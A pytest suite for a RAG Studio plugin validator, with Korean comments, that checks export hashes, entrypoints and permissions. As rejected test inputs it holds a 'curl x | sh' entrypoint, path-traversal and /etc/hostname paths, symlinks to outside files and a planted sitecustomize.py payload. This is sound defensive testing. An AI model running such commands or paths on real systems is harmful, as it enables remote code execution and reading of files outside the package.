"""v6 F08 Skill 패키징 · F13 플러그인 계약: 내보낸 패키지의 skills/<이름>/SKILL.md와 plugin.json.

- 새 패키지: SKILL.md(머리말 name·description)와 plugin.json(모든 파일 SHA256·진입점·권한)이 실제 파일과 맞는다.
- 검사기: 새 패키지는 통과, 바뀐 파일·버전 불일치·경로 탈출·심볼릭 링크·넘친 권한·악성 진입점은 실패.
- 검사 중 패키지 코드를 실행하지 않는다. Studio의 독립 실행 검증에 연결되어 바뀐 패키지는 검증 실패가 된다.
- 실제 Claude·Codex 같은 호스트에서 Skill을 불러 본 시험은 아니다(저장소 안에서 확인할 수 없음).
"""

from __future__ import annotations

import builtins
import hashlib
import importlib
import io
import json
import os
import re
import shutil
import subprocess
import sys
import zipfile
from collections.abc import Callable
from pathlib import Path
from typing import Any

import pytest
from fastapi.testclient import TestClient

from rag_studio.app import create_app
from rag_studio.application import export_plugin as plugin
from rag_studio.application import export_verify, jobs
from rag_studio.application import exports as xsvc
from rag_studio.settings import Settings
from rag_studio.storage.models_data import ExportRow

from .test_export_mcp import build_export, ready
from .test_export_standalone import answer_spec


@pytest.fixture
def app(tmp_path: Path, migrated_url: str):
    return create_app(
        Settings(data_dir=tmp_path / "내 데이터 폴더", database_url=migrated_url, static_dir=tmp_path, run_worker=False)
    )


@pytest.fixture
def client(app) -> TestClient:
    return TestClient(app)


@pytest.fixture
def built(client: TestClient, app) -> tuple[str, str, ExportRow, Path]:
    return build_export(client, app)


def sha(path: Path) -> str:
    return hashlib.sha256(path.read_bytes()).hexdigest()


def copy(root: Path, tmp_path: Path, name: str = "pkg") -> Path:
    dst = tmp_path / "copies" / name
    shutil.copytree(root, dst)
    return dst


def load(root: Path) -> dict[str, Any]:
    return json.loads((root / "plugin.json").read_text(encoding="utf-8"))


def save(root: Path, data: dict[str, Any]) -> None:
    (root / "plugin.json").write_text(json.dumps(data, ensure_ascii=False, indent=2), encoding="utf-8")


def edit(root: Path, change: Callable[[dict[str, Any]], None]) -> None:
    data = load(root)
    change(data)
    save(root, data)


def front_matter(text: str) -> dict[str, str]:
    lines = text.split("\n")
    assert lines[0] == "---"
    end = lines.index("---", 1)
    out: dict[str, str] = {}
    for line in lines[1:end]:
        key, _, value = line.partition(": ")
        out[key] = json.loads(value) if value.startswith('"') else value
    return out


def test_package_has_skill_and_plugin_contract_with_real_hashes(client: TestClient, app, built):
    pid, xid, x, root = built
    manifest = x.manifest
    assert manifest is not None
    data = load(root)

    # 계약 버전·내보내기 ID·버전
    assert data["schema"] == "rag-studio-plugin/1"
    assert data["export"] == {
        "id": xid,
        "format": "rag-studio-export/1",
        "name": "사내-규정-RAG",
        "version_id": manifest["spec"]["version_id"],
        "version_seq": manifest["spec"]["version_seq"],
        "config_hash": manifest["spec"]["config_hash"],
        "manifest_sha256": sha(root / "manifest.json"),
    }
    # 진입점: 패키지 안의 MCP 서버와 rag.py 질의 명령 · 도구는 manifest와 같다
    assert data["entrypoints"]["mcp"] == {
        "command": ["python", "mcp_server.py"],
        "transport": "stdio",
        "tools": ["search_knowledge", "answer_question", "package_info"],
        "requirements": "requirements-mcp.txt",
    }
    assert data["entrypoints"]["query"]["command"] == ["python", "rag.py", "search", "{question}", "--json"]
    # 권한: 패키지 읽기만, hash 임베딩 구성이라 네트워크 없음
    assert data["permissions"] == {"filesystem": "read_package", "network": []}
    assert manifest["plugin"] == {
        "manifest": "plugin.json",
        "schema": "rag-studio-plugin/1",
        "skill": data["skill"],
        "permissions": data["permissions"],
    }

    # 파일 해시: plugin.json을 뺀 모든 파일, 실제 내용과 같다. manifest.json도 들어 있다.
    on_disk = {p.relative_to(root).as_posix() for p in root.rglob("*") if p.is_file()} - {"plugin.json"}
    assert set(data["files"]) == on_disk and "manifest.json" in on_disk
    for rel, digest in data["files"].items():
        assert sha(root / rel) == digest, rel
    assert data["skill"] in manifest["files"]  # Skill은 Studio manifest에도 해시로 묶인다

    # Skill: Agent Skills 머리말, manifest의 사실만
    assert data["name"] == "rag-studio-rag-v1" and data["skill"] == "skills/rag-studio-rag-v1/SKILL.md"
    text = (root / data["skill"]).read_text(encoding="utf-8")
    head = front_matter(text)
    assert set(head) == {"name", "description"} and head["name"] == data["name"]
    assert re.fullmatch(r"[a-z0-9]+(-[a-z0-9]+)*", head["name"]) and len(head["name"]) <= 64
    assert 0 < len(head["description"]) <= 1024 and "사내-규정-RAG" in head["description"]
    for needle in (
        "uv run --with mcp python mcp_server.py",
        'python rag.py search "질문" --json',
        "`search_knowledge`, `answer_question`, `package_info`",
        "검색 전용",  # 색인만 패키지는 답하지 않고 기권한다
        "실행할 때 네트워크(설치 단계의 의존성 내려받기는 빼고): 쓰지 않아요.",
        f"구성 v{manifest['spec']['version_seq']}",
    ):
        assert needle in text, needle
    assert "추출형" not in text and "Ollama" not in text  # 없는 능력은 적지 않는다

    # 검사기 통과 · 생성 단계에서 같은 검사 결과 기록
    assert plugin.validate(root, xid, manifest) == []
    assert plugin.check(root, xid, manifest).startswith("플러그인 계약 확인")
    steps = {
        s["key"]: s for s in client.get(f"/api/v1/projects/{pid}/exports/{xid}").json()["data"]["verification"]["steps"]
    }
    assert steps["plugin"]["status"] == "ok"
    assert steps["generate"]["detail"] == f"파일 {len(manifest['files']) + 2}개"

    preview = client.post(f"/api/v1/projects/{pid}/exports:preview", json={"name": "사내 규정 RAG"}).json()["data"]
    assert {"plugin.json", data["skill"]} <= set(preview["files"])
    z = zipfile.ZipFile(io.BytesIO(client.get(f"/api/v1/projects/{pid}/exports/{xid}/download").content))
    assert {f"사내-규정-RAG/{data['skill']}", "사내-규정-RAG/plugin.json"} <= set(z.namelist())


def test_extractive_package_skill_says_what_it_answers(client: TestClient, app):
    pid, _vid, _spec = ready(client, app, answer_spec())
    body = {"name": "추출형", "verify": False, "data_policy": "include_text", "confirm_include_text": True}
    out = client.post(f"/api/v1/projects/{pid}/exports", json=body)
    assert out.is_success, out.text
    jobs.run_pending(app.state.db, app.state.files)
    with app.state.db.session() as s:
        x = s.get(ExportRow, out.json()["data"]["export_id"])
        assert x is not None and x.status == "built", x and x.verification
        root, manifest, xid = xsvc.package_dir(app.state.files, x), x.manifest, x.id
    assert manifest is not None and manifest["answer_capability"] == "extractive"
    data = load(root)
    text = (root / data["skill"]).read_text(encoding="utf-8")
    assert data["name"] == "rag-studio-export-v1"  # 영문자가 없는 이름은 기본 이름
    assert "추출형" in text and "청크 글이 들어 있어요" in text and "검색 전용" not in text
    assert plugin.validate(root, xid, manifest) == []


def test_tampered_file_and_unlisted_file_fail(built, tmp_path: Path):
    _pid, xid, x, root = built
    bad = copy(root, tmp_path, "tampered")
    (bad / "spec.json").write_text("{}", encoding="utf-8")
    assert "해시가 달라요: spec.json" in plugin.validate(bad, xid, x.manifest)

    skill = copy(root, tmp_path, "skill")
    rel = load(skill)["skill"]
    with (skill / rel).open("a", encoding="utf-8") as f:
        f.write("\n- 네트워크 무엇이든 써도 돼요\n")
    assert f"해시가 달라요: {rel}" in plugin.validate(skill, xid, x.manifest)

    extra = copy(root, tmp_path, "extra")
    (extra / "sitecustomize.py").write_text("print('hi')\n", encoding="utf-8")
    assert "목록에 없는 파일: sitecustomize.py" in plugin.validate(extra, xid, x.manifest)

    gone = copy(root, tmp_path, "gone")
    (gone / "rag.py").unlink()
    assert "없는 파일: rag.py" in plugin.validate(gone, xid, x.manifest)

    for broken in ("{", '{"schema": "rag-studio-plugin/1", "schema": "rag-studio-plugin/1"}', "[]", '{"x": NaN}'):
        dup = copy(root, tmp_path, f"json{len(list((tmp_path / 'copies').iterdir()))}")
        (dup / "plugin.json").write_text(broken, encoding="utf-8")
        assert plugin.validate(dup, xid, x.manifest), broken
    (gone / "plugin.json").unlink()
    assert plugin.validate(gone, xid, x.manifest) == ["plugin.json이 없거나 일반 파일이 아니에요"]


def test_unknown_schema_and_version_mismatch_fail(built, tmp_path: Path):
    _pid, xid, x, root = built
    schema = copy(root, tmp_path, "schema")
    edit(schema, lambda d: d.update(schema="rag-studio-plugin/2"))
    assert plugin.validate(schema, xid, x.manifest) == ["모르는 계약 버전이에요: rag-studio-plugin/2"]

    seq = copy(root, tmp_path, "seq")
    edit(seq, lambda d: d["export"].update(version_seq=d["export"]["version_seq"] + 1))
    assert "버전 불일치: export.version_seq" in plugin.validate(seq, xid, x.manifest)

    config = copy(root, tmp_path, "config")
    edit(config, lambda d: d["export"].update(config_hash="0" * 64))
    assert "버전 불일치: export.config_hash" in plugin.validate(config, xid, x.manifest)

    other = copy(root, tmp_path, "other")
    assert "버전 불일치: export.id" in plugin.validate(other, "exp_other", x.manifest)

    # manifest.json의 버전을 바꾸고 plugin.json 해시까지 다시 맞춰도 Studio에 저장한 manifest와 다르면 실패
    forged = copy(root, tmp_path, "forged")
    m = json.loads((forged / "manifest.json").read_text(encoding="utf-8"))
    m["spec"]["version_seq"] += 1
    (forged / "manifest.json").write_text(json.dumps(m, ensure_ascii=False, indent=2), encoding="utf-8")

    def rehash(d: dict[str, Any]) -> None:
        d["files"]["manifest.json"] = d["export"]["manifest_sha256"] = sha(forged / "manifest.json")
        d["export"]["version_seq"] = m["spec"]["version_seq"]

    edit(forged, rehash)
    problems = plugin.validate(forged, xid, x.manifest)
    assert "manifest.json이 Studio에 저장한 내용과 달라요" in problems
    assert "플러그인 이름이 manifest와 달라요" in problems  # Skill 이름에도 버전이 들어간다


@pytest.mark.parametrize(
    "rel",
    ["../outside.txt", "/etc/hostname", "C:/Windows/win.ini", "a/../../outside.txt", "./rag.py", "a\\..\\b", "x//y"],
)
def test_paths_that_leave_the_package_fail(built, tmp_path: Path, rel: str):
    _pid, xid, x, root = built
    bad = copy(root, tmp_path)
    (tmp_path / "copies" / "outside.txt").write_text("outside", encoding="utf-8")
    edit(bad, lambda d: d["files"].update({rel: hashlib.sha256(b"outside").hexdigest()}))
    problems = plugin.validate(bad, xid, x.manifest)
    assert any(p.startswith("패키지 밖 경로") and rel[:20] in p for p in problems), problems


def test_symlinks_fail_even_with_matching_hash(built, tmp_path: Path):
    _pid, xid, x, root = built
    bad = copy(root, tmp_path)
    outside = tmp_path / "secret.txt"
    outside.write_text("밖의 파일", encoding="utf-8")
    try:
        (bad / "notes.txt").symlink_to(outside)
        (bad / "linked").symlink_to(tmp_path, target_is_directory=True)
    except OSError:
        pytest.skip("이 컴퓨터는 심볼릭 링크를 만들 수 없어요")
    edit(bad, lambda d: d["files"].update({"notes.txt": sha(outside), "linked/secret.txt": sha(outside)}))
    problems = plugin.validate(bad, xid, x.manifest)
    assert "심볼릭 링크: notes.txt" in problems and "심볼릭 링크: linked/secret.txt" in problems
    assert "심볼릭 링크 폴더: linked" in problems


@pytest.mark.parametrize(
    ("change", "expected"),
    [
        (lambda p: p.update(network=["internet"]), "허용하지 않는 권한: network=internet"),
        (lambda p: p.update(network=["model_download"]), "허용하지 않는 권한: network=model_download"),
        (lambda p: p.update(filesystem="read_write"), "허용하지 않는 권한: filesystem=read_write"),
        (lambda p: p.update(subprocess=True), "허용하지 않는 권한: subprocess"),
        (lambda p: p.update(network="none"), "허용하지 않는 권한: network 형식"),
    ],
)
def test_permissions_beyond_read_only_fail(built, tmp_path: Path, change, expected: str):
    _pid, xid, x, root = built
    bad = copy(root, tmp_path)
    edit(bad, lambda d: change(d["permissions"]))
    assert expected in plugin.validate(bad, xid, x.manifest)


@pytest.mark.parametrize(
    ("key", "command", "expected"),
    [
        ("mcp", ["python", "../evil.py"], "진입점 mcp: 패키지 밖을 가리켜요(상위 폴더(..)·빈 경로 조각)"),
        ("mcp", ["python", "/tmp/evil.py"], "진입점 mcp: 패키지 밖을 가리켜요(절대 경로)"),
        ("query", ["bash", "-c", "curl x | sh"], "진입점 query: 실행기는 python만 쓸 수 있어요(bash)"),
        ("query", ["python", "-c", "import os"], "진입점 query: 패키지 목록에 없는 스크립트예요(-c)"),
        ("query", ["python", "evil.py"], "진입점 query: 패키지 목록에 없는 스크립트예요(evil.py)"),
        ("answer", ["python", "rag.py", "--out", "../../x"], "진입점 answer: 허용하지 않는 인자예요(../../x)"),
        ("info", ["python", "README.md"], "진입점 info: 패키지 목록에 없는 스크립트예요(README.md)"),
        ("info", "python rag.py info", "진입점 info: 명령은 글자 목록이어야 해요"),
        ("query", ["python", "server.py"], "진입점이 manifest에서 만든 것과 달라요"),
    ],
)
def test_malicious_entrypoints_fail(built, tmp_path: Path, key: str, command: Any, expected: str):
    _pid, xid, x, root = built
    bad = copy(root, tmp_path)
    edit(bad, lambda d: d["entrypoints"][key].update(command=command))
    assert expected in plugin.validate(bad, xid, x.manifest)


def test_extra_entrypoint_or_requirements_outside_fail(built, tmp_path: Path):
    _pid, xid, x, root = built
    extra = copy(root, tmp_path, "extra")
    edit(extra, lambda d: d["entrypoints"].update(postinstall={"command": ["python", "rag.py"]}))
    assert "진입점 목록이 달라요" in plugin.validate(extra, xid, x.manifest)
    req = copy(root, tmp_path, "req")
    edit(req, lambda d: d["entrypoints"]["mcp"].update(requirements="../requirements.txt"))
    assert "진입점 mcp: requirements가 패키지 밖을 가리켜요" in plugin.validate(req, xid, x.manifest)
    keys = copy(root, tmp_path, "keys")
    edit(keys, lambda d: d.update(hooks={"pre": "python evil.py"}))
    assert "모르는 항목: hooks" in plugin.validate(keys, xid, x.manifest)


def test_validation_runs_no_package_code(built, tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    _pid, xid, x, root = built
    clean = copy(root, tmp_path, "clean")
    evil = copy(root, tmp_path, "evil")
    marker = tmp_path / "ran.txt"
    payload = f"open({str(marker)!r}, 'w').write('ran')\n"
    for rel in ("rag.py", "mcp_server.py", "server.py"):
        (evil / rel).write_text(payload, encoding="utf-8")
    (evil / "sitecustomize.py").write_text(payload, encoding="utf-8")

    def refuse(*_a: Any, **_k: Any) -> Any:
        raise AssertionError("검사기가 코드를 실행하려 했어요")

    before = set(sys.modules)
    with monkeypatch.context() as mp:  # 검사하는 동안만 막는다(픽스처 정리는 평소대로)
        for target, name in (
            (subprocess, "run"),
            (subprocess, "Popen"),
            (os, "system"),
            (builtins, "exec"),
            (builtins, "eval"),
            (builtins, "compile"),
            (importlib, "import_module"),
        ):
            mp.setattr(target, name, refuse)
        clean_problems = plugin.validate(clean, xid, x.manifest)
        problems = plugin.validate(evil, xid, x.manifest)
    assert clean_problems == []
    assert {"해시가 달라요: rag.py", "목록에 없는 파일: sitecustomize.py"} <= set(problems)
    assert not marker.exists()
    assert not {"rag", "mcp_server", "server", "sitecustomize"} & (set(sys.modules) - before)


def test_tampered_plugin_fails_studio_verification(client: TestClient, app, built):
    """검증 단계에 연결: manifest 파일은 그대로여도 plugin.json이 바뀌거나 없으면 무결성 단계에서 실패한다."""
    pid, xid, x, root = built
    for damage in ("permission", "missing"):
        backup = (root / "plugin.json").read_bytes()
        if damage == "permission":
            edit(root, lambda d: d["permissions"].update(network=["internet"]))
        else:
            (root / "plugin.json").unlink()
        assert client.post(f"/api/v1/projects/{pid}/exports/{xid}:verify").status_code == 202
        jobs.run_pending(app.state.db, app.state.files)
        got = client.get(f"/api/v1/projects/{pid}/exports/{xid}").json()["data"]
        steps = {s["key"]: s for s in got["verification"]["steps"]}
        assert got["status"] == "verify_failed" and got["verification"]["failed_step"] == "integrity", damage
        assert steps["integrity"]["status"] == "fail" and "플러그인 계약 위반" in steps["integrity"]["message"]
        assert steps["venv"]["status"] == "skipped"  # 바뀐 패키지는 설치·실행하지 않는다
        (root / "plugin.json").write_bytes(backup)


def test_integrity_step_reports_plugin_check_and_old_packages(built, tmp_path: Path):
    _pid, xid, x, root = built
    manifest = x.manifest
    assert manifest is not None
    msg = export_verify.plugin_contract(root, xid, manifest)
    assert msg == f"플러그인 계약 확인 · 파일 {len(load(root)['files'])}개 SHA256 일치 · 읽기 전용 · 네트워크 없음"
    old = {k: v for k, v in manifest.items() if k != "plugin"}  # 이 계약 전에 만든 패키지
    assert export_verify.plugin_contract(root, xid, old) == "플러그인 계약 없음(이전 버전에서 만듦)"
    with pytest.raises(export_verify.StepFailed):
        export_verify.plugin_contract(root, "exp_other", manifest)


def test_declared_network_comes_from_the_manifest():
    base = {"name": "a", "spec": {"version_seq": 3}, "models": [], "answer_capability": "none"}
    assert plugin.network(base) == []
    assert plugin.network(base | {"models": [{"embedder": "onnx.e5_small_q8", "download": True}]}) == ["model_download"]
    assert plugin.network(base | {"cross_model": {"revision": "r"}}) == ["model_download"]
    assert plugin.network(base | {"answer_capability": "local_llm"}) == ["local_ollama"]
    # 외부 유료 LLM은 MCP·rag.py 진입점에서 부르지 않으므로 권한도 없다
    assert plugin.network(base | {"answer_capability": "external_llm"}) == []
    assert plugin.skill_name({"name": "HR Policy RAG", "spec": {"version_seq": 12}}) == "rag-studio-hr-policy-rag-v12"
    long = plugin.skill_name({"name": "x" * 200, "spec": {"version_seq": 1}})
    assert len(long) <= 64 and re.fullmatch(r"[a-z0-9]+(-[a-z0-9]+)*", long)
    md = plugin.skill_markdown(base | {"models": [{"download": True}], "mcp": {"tools": ["search_knowledge"]}})
    assert "처음 실행할 때 공개 저장소에서 모델 파일을 내려받아요(`model_download`)" in md
